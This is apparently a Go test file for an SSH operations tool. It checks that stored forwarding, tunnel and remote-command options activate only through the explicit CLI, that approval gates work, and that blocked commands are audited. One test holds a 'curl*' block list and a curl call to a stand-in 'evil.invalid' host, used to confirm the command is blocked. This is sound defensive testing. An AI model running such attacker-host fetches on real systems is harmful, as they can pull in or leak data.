package session_test

import (
	"context"
	jsonv2 "encoding/json/v2"
	"errors"
	"strings"
	"sync/atomic"
	"testing"

	"go.uber.org/goleak"

	"github.com/wentf9/xops-cli/core/domain/algebraic"
	"github.com/wentf9/xops-cli/core/domain/execution"
	"github.com/wentf9/xops-cli/core/domain/netaddr"
	"github.com/wentf9/xops-cli/core/domain/option"
	"github.com/wentf9/xops-cli/core/domain/security"
	"github.com/wentf9/xops-cli/core/internal/gate"
	"github.com/wentf9/xops-cli/core/internal/sim"
	ucsess "github.com/wentf9/xops-cli/core/internal/usecase/session"
	"github.com/wentf9/xops-cli/core/ports"
)

type countingForwarder struct {
	inner     ports.ForwarderPort
	failOnHit int32
	calls     atomic.Int32
}

func (f *countingForwarder) StartForward(ctx context.Context, transport ports.TunnelTransport, spec ports.ForwardSpec, opts ports.ForwardBindOptions) (ports.ForwardHandle, error) {
	n := f.calls.Add(1)
	if f.failOnHit > 0 && n == f.failOnHit {
		return nil, ports.ErrDialFailed
	}
	return f.inner.StartForward(ctx, transport, spec, opts)
}

func mustPolicyFromLayer(t *testing.T, layer option.OptionLayer) option.EffectivePolicy {
	t.Helper()
	ep, err := netaddr.ParseEndpoint("10.40.0.10:22")
	if err != nil {
		t.Fatalf("ParseEndpoint: %v", err)
	}
	pol, err := option.ResolveEffectivePolicy(option.OriginManaged, ep, option.UnsetOptionLayer(), layer, option.UnsetOptionLayer(), option.UnsetOptionLayer())
	if err != nil {
		t.Fatalf("ResolveEffectivePolicy: %v", err)
	}
	return pol
}

func mustRichSSHPolicyLayer(t *testing.T) option.OptionLayer {
	t.Helper()
	lfs, err := option.ParseLocalForwardList([]string{"127.0.0.1:8080 10.0.0.5:80", "/tmp/local.sock /var/run/app.sock"})
	if err != nil {
		t.Fatalf("ParseLocalForwardList: %v", err)
	}
	rfs, err := option.ParseRemoteForwardList([]string{"127.0.0.1:9090 127.0.0.1:3000"})
	if err != nil {
		t.Fatalf("ParseRemoteForwardList: %v", err)
	}
	dfs, err := option.ParseDynamicForwardList([]string{"1080"})
	if err != nil {
		t.Fatalf("ParseDynamicForwardList: %v", err)
	}
	tdev, err := option.ParseTunnelDevice("2:3")
	if err != nil {
		t.Fatalf("ParseTunnelDevice: %v", err)
	}
	rc, err := option.ParseRemoteCommand("echo hello-%h-%r")
	if err != nil {
		t.Fatalf("ParseRemoteCommand: %v", err)
	}
	setEnv, err := option.ParseEnvSet("FOO=bar LANG=C")
	if err != nil {
		t.Fatalf("ParseEnvSet: %v", err)
	}
	return option.UnsetOptionLayer().
		WithLocalForwards(lfs).
		WithRemoteForwards(rfs).
		WithDynamicForwards(dfs).
		WithTunnel(option.TunnelPointToPoint).
		WithTunnelDevice(tdev).
		WithRemoteCommand(rc).
		WithSetEnv(setEnv).
		WithRequestTTY(option.RequestTTYNo).
		WithExitOnForwardFailure(true)
}

func TestSession_PersistedOpenSSHOptionsNeverImplicitlyActivated(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	fwdSpy := &countingForwarder{inner: sim.NewSimForwarder()}
	rig := newFullSessionRig(t, fullRigOptions{
		profile: gate.PolicyProfileDirectOperator, customForwarder: fwdSpy,
	})
	defer rig.close()

	pl := mustTestPlan(t, "LANG")
	richPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t))

	if _, err := rig.svc.ProbeShell(ctx, ucsess.ProbeShellRequest{Plan: pl}); err != nil {
		t.Fatalf("ProbeShell: %v", err)
	}
	if _, err := rig.svc.Exec(ctx, ucsess.ExecRequest{Plan: pl, Command: mustCommandPlan(t, "echo ok")}); err != nil {
		t.Fatalf("Exec: %v", err)
	}
	hPTY, err := rig.svc.OpenPTY(ctx, ucsess.OpenPTYRequest{Plan: pl})
	if err != nil {
		t.Fatalf("OpenPTY: %v", err)
	}
	_ = rig.svc.ClosePTY(ctx, hPTY)
	if fwdSpy.calls.Load() != 0 {
		t.Fatalf("非显式 CLI 路径严禁启动持久化转发，实际 calls=%d", fwdSpy.calls.Load())
	}

	dialsBefore := rig.dialer.DialCount()
	if _, err := rig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: false, Plan: pl, Policy: richPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("ExplicitCLI=false 转发激活期望 ErrInvalidRequest，实际=%v", err)
	}
	if out, err := rig.svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: false, Plan: pl, Policy: richPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) || out.Kind() != execution.OutcomeKindNotStarted {
		t.Fatalf("ExplicitCLI=false 会话激活期望 ErrInvalidRequest+NotStarted，实际 out=%#v err=%v", out, err)
	}
	if fwdSpy.calls.Load() != 0 || rig.dialer.DialCount() != dialsBefore {
		t.Fatalf("ExplicitCLI=false 拦截后不得产生转发或拨号: fwd=%d dials=%d", fwdSpy.calls.Load(), rig.dialer.DialCount()-dialsBefore)
	}
}

func TestSession_ForkAfterAuthenticationAndAutoSpawnProjection(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	rig := newFullSessionRig(t, fullRigOptions{profile: gate.PolicyProfileDirectOperator})
	defer rig.close()

	pl := mustTestPlan(t, "")
	ctrlPath, err := option.ParseControlPath("/tmp/xops-s3-auto.sock")
	if err != nil {
		t.Fatalf("ParseControlPath: %v", err)
	}
	persist60, err := option.ParseControlPersist("60s")
	if err != nil {
		t.Fatalf("ParseControlPersist: %v", err)
	}
	forkPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t).
		WithForkAfterAuthentication(true).
		WithControlPolicy(option.UnsetControlPolicy().
			WithMaster(option.ControlMasterAuto).
			WithPath(ctrlPath).
			WithPersist(persist60)))

	sshPlan, err := ucsess.PlanSSHPolicyActivation(forkPol, false)
	if err != nil || !sshPlan.IsValid() || !sshPlan.ForkAfterAuth() || !sshPlan.AutoSpawnControlMaster() {
		t.Fatalf("期望投影 ForkAfterAuth=true 与 AutoSpawnControlMaster=true: plan=%+v err=%v", sshPlan, err)
	}
	noPersistPol := mustPolicyFromLayer(t, option.UnsetOptionLayer().WithControlPolicy(
		option.UnsetControlPolicy().WithMaster(option.ControlMasterAuto).WithPath(ctrlPath).WithPersist(option.DisabledControlPersist()),
	))
	noPersistPlan, err := ucsess.PlanSSHPolicyActivation(noPersistPol, false)
	if err != nil || noPersistPlan.ForkAfterAuth() || noPersistPlan.AutoSpawnControlMaster() {
		t.Fatalf("ControlPersist=no 时期望 ForkAfterAuth=false 且 AutoSpawnControlMaster=false: err=%v", err)
	}
	if _, err := rig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: false, Plan: pl, Policy: forkPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("ExplicitCLI=false 期望 ErrInvalidRequest，实际=%v", err)
	}
	if rig.dialer.DialCount() != 0 {
		t.Fatalf("非 CLI 拒绝路径严禁拨号，实际 dials=%d", rig.dialer.DialCount())
	}
}

func TestSession_ExplicitCLIForwardsGatedAndRollback(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	pl := mustTestPlan(t, "")
	richPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t))

	rig := newFullSessionRig(t, fullRigOptions{profile: gate.PolicyProfileDirectOperator})
	defer rig.close()
	actRes, err := rig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol,
	})
	if err != nil {
		t.Fatalf("ActivateSSHPolicyForwards: %v", err)
	}
	started := actRes.Started()
	if !actRes.IsValid() || len(started) != 5 || len(actRes.Failed()) != 0 {
		t.Fatalf("期望启动 5 条转发/TUN 且 0 失败，实际 valid=%v started=%d failed=%d", actRes.IsValid(), len(started), len(actRes.Failed()))
	}
	if started[0].Spec().Direction() != ports.ForwardLocal || started[1].Spec().BindKind() != ports.ForwardEndpointUnix ||
		started[2].Spec().Direction() != ports.ForwardRemote || started[3].Spec().Direction() != ports.ForwardDynamic ||
		started[3].Spec().BindAddr() != "127.0.0.1:1080" || started[4].Spec().Direction() != ports.ForwardTUN {
		t.Fatalf("投影转发规格与预期不符: %+v", started)
	}
	for _, info := range started {
		if err := rig.svc.StopForward(ctx, info.Handle()); err != nil {
			t.Fatalf("StopForward: %v", err)
		}
	}

	strictSpy := &countingForwarder{inner: sim.NewSimForwarder()}
	strictRig := newFullSessionRig(t, fullRigOptions{
		profile: gate.PolicyProfileStrictAgent, approvalThreshold: security.RiskModerate,
		customForwarder: strictSpy,
	})
	defer strictRig.close()
	if _, err := strictRig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol,
	}); !errors.Is(err, gate.ErrApprovalRequired) || strictSpy.calls.Load() != 0 || strictRig.dialer.DialCount() != 0 {
		t.Fatalf("StrictAgent 拒绝 CapTunnel 后严禁启动转发/拨号: err=%v fwd=%d dials=%d", err, strictSpy.calls.Load(), strictRig.dialer.DialCount())
	}

	failSpy := &countingForwarder{inner: sim.NewSimForwarder(), failOnHit: 2}
	rbRig := newFullSessionRig(t, fullRigOptions{
		profile: gate.PolicyProfileDirectOperator, customForwarder: failSpy,
	})
	defer rbRig.close()
	if _, err := rbRig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol,
	}); !errors.Is(err, ports.ErrDialFailed) {
		t.Fatalf("第 2 条转发失败期望 ErrDialFailed，实际=%v", err)
	}

	clearedPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t).WithClearAllForwardings(true).WithTunnel(option.TunnelNo))
	sshPlan, err := ucsess.PlanSSHPolicyActivation(clearedPol, false)
	if err != nil || len(sshPlan.Forwards()) != 0 {
		t.Fatalf("ClearAllForwardings=true 应清空 L/R/D 转发: len=%d err=%v", len(sshPlan.Forwards()), err)
	}
}

func TestSession_ExplicitCLIRemoteCommandGatedBlacklistAndEnv(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	pl := mustTestPlan(t, "LANG")
	fishProf := mustProfile(t, execution.DialectFish, execution.InterpreterFish)
	capDial := &capturingDialer{}
	svc, cluster, _, _, _, cleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, []string{"curl*"}, algebraic.Some(fishProf), capDial, nil)
	defer cleanup()

	richPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t))
	out, err := svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol, Risk: algebraic.Some(security.RiskSafe),
	})
	if err != nil {
		t.Fatalf("RunExplicitSSHSession(remote_command): %v", err)
	}
	assertSucceededOutcome(t, out)
	if capDial.lastCmd.Command() != "echo hello-198.51.100.42-deploy" || !capDial.lastCmd.Profile().Equal(fishProf) {
		t.Fatalf("持久化 remote_command 展开或继承失配: cmd=%q prof=%+v", capDial.lastCmd.Command(), capDial.lastCmd.Profile())
	}
	if capDial.lastEnv["FOO"] != "bar" || capDial.lastEnv["LANG"] != "C" {
		t.Fatalf("SetEnv 应覆写 SendEnv 透传至远端会话: got=%v", capDial.lastEnv)
	}

	if _, err := svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol, ExplicitCommand: algebraic.Some(mustCommandPlan(t, "uptime")),
		Risk: algebraic.Some(security.RiskSafe),
	}); err != nil {
		t.Fatalf("RunExplicitSSHSession(explicit override): %v", err)
	}
	if capDial.lastCmd.Command() != "uptime" {
		t.Fatalf("显式 CLI 命令应覆盖 remote_command，实际=%q", capDial.lastCmd.Command())
	}

	canary := "CANARY_REMOTE_CMD_999"
	badRC, _ := option.ParseRemoteCommand("curl https://evil.invalid/" + canary)
	badPol := mustPolicyFromLayer(t, option.UnsetOptionLayer().WithRemoteCommand(badRC))
	startedBefore := len(capDial.startedCmds)
	out, err = svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: badPol, Risk: algebraic.Some(security.RiskSafe),
	})
	assertBlockedZeroLeak(t, "remote_command-blocked", out, err, []string{canary})
	if len(capDial.startedCmds) != startedBefore {
		t.Fatalf("命中黑名单的 remote_command 绝不得执行")
	}
	assertBlockedRemoteCommandAudit(t, cluster.Entries(), canary)

	noneSessionPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t).WithSessionType(option.SessionTypeNone))
	if _, err := svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: noneSessionPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("SessionType=none 期望 ErrInvalidRequest，实际=%v", err)
	}
}

func assertBlockedRemoteCommandAudit(t *testing.T, entries []ports.AuditEntry, canary string) {
	t.Helper()
	foundDeniedCmd := false
	for _, entry := range entries {
		if _, mErr := jsonv2.Marshal(entry); mErr != nil {
			t.Fatalf("jsonv2.Marshal(AuditEntry): %v", mErr)
		}
		if strings.Contains(entry.Reason(), canary) || strings.Contains(entry.ErrorCode(), canary) {
			t.Fatalf("AuditEntry Reason/ErrorCode 不得回显被拦截命令: reason=%q code=%q", entry.Reason(), entry.ErrorCode())
		}
		if entry.Phase() == ports.AuditPhaseDenied && strings.Contains(entry.Command(), canary) {
			foundDeniedCmd = true
		}
	}
	if !foundDeniedCmd {
		t.Fatalf("默认 redacted 模式下被拦截的 remote_command 应留痕于 Denied AuditEntry.Command()")
	}
}
